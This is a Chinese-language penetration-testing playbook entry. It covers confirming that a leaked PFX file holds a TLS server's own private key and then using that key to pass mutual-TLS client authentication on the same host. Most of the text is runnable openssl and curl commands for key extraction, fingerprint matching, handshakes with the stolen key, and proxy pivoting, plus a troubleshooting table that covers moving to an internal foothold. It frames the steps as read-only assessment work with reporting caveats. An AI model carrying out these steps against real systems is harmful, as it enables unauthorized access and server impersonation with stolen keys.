# TLS 服务端自身私钥泄露 → 复用为同机 mTLS 客户端凭据

> 上游：容器怎么拿到见 kb `as400-ftp-ifs-worldreadable-p12-kdb-mtls-keystore`（id=916），口令怎么还原见
> kb `pkcs12-pfx-offline-weakpass-mac-oracle`（id=917）。本条补的是最容易漏判的一步：
> **这个 pfx 到底是谁的私钥，以及它能开哪扇门。**

## 0. 前置条件

- 已有 `.pfx` / `.p12` 本地副本（低权 FTP/IFS、共享盘、配置目录、备份包均可），口令为空或已离线还原。
- 目标 `<TLS_HOST>:443` 可达：直连，或经 SOCKS5 / HTTP CONNECT（企业 Squid、自建 chainproxy）。
- `openssl 3.x`、`curl`。
- 纪律：全程只读。只做一次握手 + 一次 GET `/`，不调业务接口，不写目标。

## 1. 先给容器定性：它是服务端私钥，还是客户端私钥？

这是本条的核心判据，不比对就下结论会严重低报或高报。

```bash
PW='<PFX_PASS>'          # 空口令写 pass:
PFX=x.pfx
TLS_HOST=<TLS_HOST>      # 例：10.0.0.10
SNI=<SNI>                # 目标 vhost 名（必须与线上一致）

# 1a) pfx 内证书的身份（私钥加密也能读）
openssl pkcs12 -in "$PFX" -passin "pass:$PW" -nokeys 2>/dev/null \
  | openssl x509 -noout -subject -issuer -serial -dates

# 1b) 线上 443 的叶证书 DER sha256（s_client 输出第一张即 leaf）
openssl s_client -connect "$TLS_HOST:443" -servername "$SNI" -showcerts </dev/null 2>/dev/null \
  | openssl x509 -outform DER | sha256sum

# 1c) pfx 内每张证书的 DER sha256（PEM 第一张常是上级/预置证书，必须逐张）
openssl pkcs12 -in "$PFX" -passin "pass:$PW" -nokeys -nodes -out pfx_certs.pem
csplit -z -f c_ -b '%02d.pem' pfx_certs.pem '/-----BEGIN CERTIFICATE-----/' '{*}'
for f in c_*.pem; do
  [ -s "$f" ] || continue
  printf '%s ' "$f"; openssl x509 -in "$f" -outform DER 2>/dev/null | sha256sum
done
```

**判据（硬信号）**

- 某个 `c_*.pem` 的 DER sha256 **逐字节等于** 1b 线上叶证书的 DER sha256
  → **这是 :443 监听器自己的服务端私钥**（不是"某个客户端证书"）。影响面立刻升级。
- 只 subject/serial 相同但 DER 不同 → 同 CA 签发的另一张证书（renew/双份），按客户端证书处理，别夸大。
- 都不匹配 → 只是普通客户端证书，走 mTLS 冒充上游机构那条线（参见 kb 649 / 629）。

> 踩坑：只比 `subject` 会误判——同名证书在旧世代/新世代各有一张。必须比 DER 哈希。

## 2. 导出可用材料

```bash
openssl pkcs12 -in "$PFX" -passin "pass:$PW" -nodes -out bundle.pem   # 私钥 + 全部证书
openssl pkey -in bundle.pem -check -noout                            # 期望 "Key is valid"
openssl x509 -in bundle.pem -noout -modulus | md5sum                 # 私钥侧
openssl rsa  -in bundle.pem -noout -modulus | md5sum                 # 与叶证书一致才算配对
```

`bundle.pem` 里私钥 + 证书链同文件，`openssl s_client` / `curl` 的 `-cert bundle.pem` 会按顺序发出整条链，
通常不必单独拆（若网关只认叶子+中间，则显式拼 `leaf.pem + inter.pem`）。

## 3. 用服务端私钥去通过客户端认证

```bash
openssl s_client -connect "$TLS_HOST:443" -servername "$SNI" \
  -cert bundle.pem -key bundle.pem \
  [-CAfile ca.pem] \
  -state -brief </dev/null
```

**成功判据**

```
Verification: OK
New, TLSv1.2, Cipher is ECDHE-RSA-AES128-GCM-SHA256
Verify return code: 0 (ok)
```

说明网关的 client-cert 校验接受了这组密钥材料。**注意这本身是个独立缺陷**：
服务端证书（EKU 通常是 serverAuth）被当作客户端身份接受，意味着网关没做 EKU/用途区分，
或该证书同时具备 clientAuth 用途 —— 落地前用 `openssl x509 -in bundle.pem -noout -text | grep -A1 'Extended Key Usage'` 看清楚，别猜。

## 4. HTTP 层回显

```bash
curl -sS -k -D - \
  --connect-to "$SNI:443:$TLS_HOST:443" \
  --cert bundle.pem --key bundle.pem \
  "https://$SNI/" -o /tmp/body.html

# 经 HTTP 代理（企业 Squid / chainproxy）时：
curl -sS -k -D - --proxy http://<PROXY_HOST>:<PROXY_PORT> \
  --connect-to "$SNI:443:$TLS_HOST:443" \
  --cert bundle.pem --key bundle.pem "https://$SNI/"
```

`--connect-to` 保持 SNI 与 Host 都是 `<SNI>`，比 `--resolve` 更可靠（代理场景下 `--resolve` 常失效）。
期望 `HTTP/1.1 200 OK` + 可信的 `Server:` 头。

**影响面按实际回显写**：本环境取到的是 IBM i Apache `Server: Apache/2.4.53 (IBM i)` 的 754B 默认
`ATEWEBSVR` 示例页，未回显任何客户数据 —— 报告写"mTLS 边界被突破、服务端私钥泄露"，
不要写成"数据泄露"。

## 5. 阴性对照（必做，决定结论真假）

用**同 CA 旧世代/已过期**的一张证书再握一次：

```bash
openssl s_client -connect "$TLS_HOST:443" -servername "$SNI" \
  -cert old_cert.pem -key old_cert.pem </dev/null
# 期望：sslv3 alert certificate unknown:SSL alert number 46
```

- **alert 46** = 服务端不认识/不信任这张客户端证书（CA 世代不符或过期）。它证明：
  ① 网关确实在校验客户端证书，不是"给什么都放行"；② 正控的 0 (ok) 是真实通过，不是假阳性。
- alert 46 出现时**不要**下"密钥材料无效"的结论 —— 这是信任库/CA 世代差异，不是私钥问题。
- 若换任何证书都 0 (ok) → 网关根本没开 mutual auth，本节与第 3 节结论都要改写。

## 6. 常见失败原因

| 现象 | 原因 | 处理 |
|---|---|---|
| `alert handshake failure (40)` | 协议/套件不匹配，或缺中间 CA | 加 `-tls1_2`；`-cert` 用 leaf+inter 全链 |
| `alert certificate unknown (46)` | 客户端证书不被信任（旧 CA 世代/过期/不在信任库） | 用与线上同世代证书；先做第 1 节 DER 比对确认是同一条链 |
| `alert bad certificate (42)` | 证书用途/格式被拒（EKU、keyUsage） | `openssl x509 -text` 核对 EKU；必要时只发 leaf |
| 握手 OK 但 HTTP 403/400 | SNI 与 Host 不一致、vhost 路由 | `--connect-to` 固定 SNI；补 `-H 'Host: <SNI>'` |
| `Connection reset` / 超时 | 源 IP 白名单、只能从内网 vantage 打 | 换内网落脚点；经 Squid `CONNECT` 保持源 IP |
| `error:...digital envelope routines::unsupported` | pfx 用了 RC2/旧算法，openssl 3 默认 provider 不认 | 加 `-legacy` 或 `-provider legacy -provider default` |
| 私钥 modulus 与证书不一致 | 比对的是 PEM 里第一张证书（常是上级 CA） | 逐张比对（§1c） |
| `curl` 拿到代理错误页/假 200 | 系统代理或 fake-ip 干扰 | 显式 `--proxy` 或 `--noproxy '*'`，别两者混用 |

## 7. 结论口径

- **成立（high）**：低权通道可下载的容器，其证书 DER 与 `<TLS_HOST>:443` 线上叶证书逐字节相同，且
  用其私钥完成 mTLS 握手（`Verify return code: 0 (ok)`）、HTTP 层拿到 200 → 写"该 HTTPS 监听器的服务端
  私钥已泄露，且可直接通过同机 mTLS 客户端认证"。
- **只到"容器可读/口令命中"没做握手**：写"私钥已导出"，不写"可访问"。
- **未做阴性对照**：不下"网关校验被突破"的结论 —— 无法区分"真通过"与"网关不校验"。
- 归因要点：ECDHE 下持有服务端私钥**不能**回溯解密历史流量；其价值是冒充服务端、以及通过信任同一
  CA 的 client-auth 面。别在报告里写成"可解密全部 HTTPS 流量"。

## 8. 取证清单

- `RETR`/取件记录：文件大小、sha256、`226 Transfer complete`
- pfx 口令命中证据（`openssl pkcs12 -noout -info` rc=0、无 `Mac verify error`）
- 私钥 `openssl pkey -check`、modulus md5 与叶证书一致
- **两侧 DER sha256 相同**的原始输出（本条最关键证据）
- `s_client` 原文：`Verification: OK` / `Verify return code: 0 (ok)` / 协议与套件
- `curl -D -` 的状态行与 `Server:` 头、响应体大小
- 阴性对照原文：`sslv3 alert certificate unknown ... alert number 46`
- 报告中 CN/serial/主机名按需打码，私钥与口令一律不落报告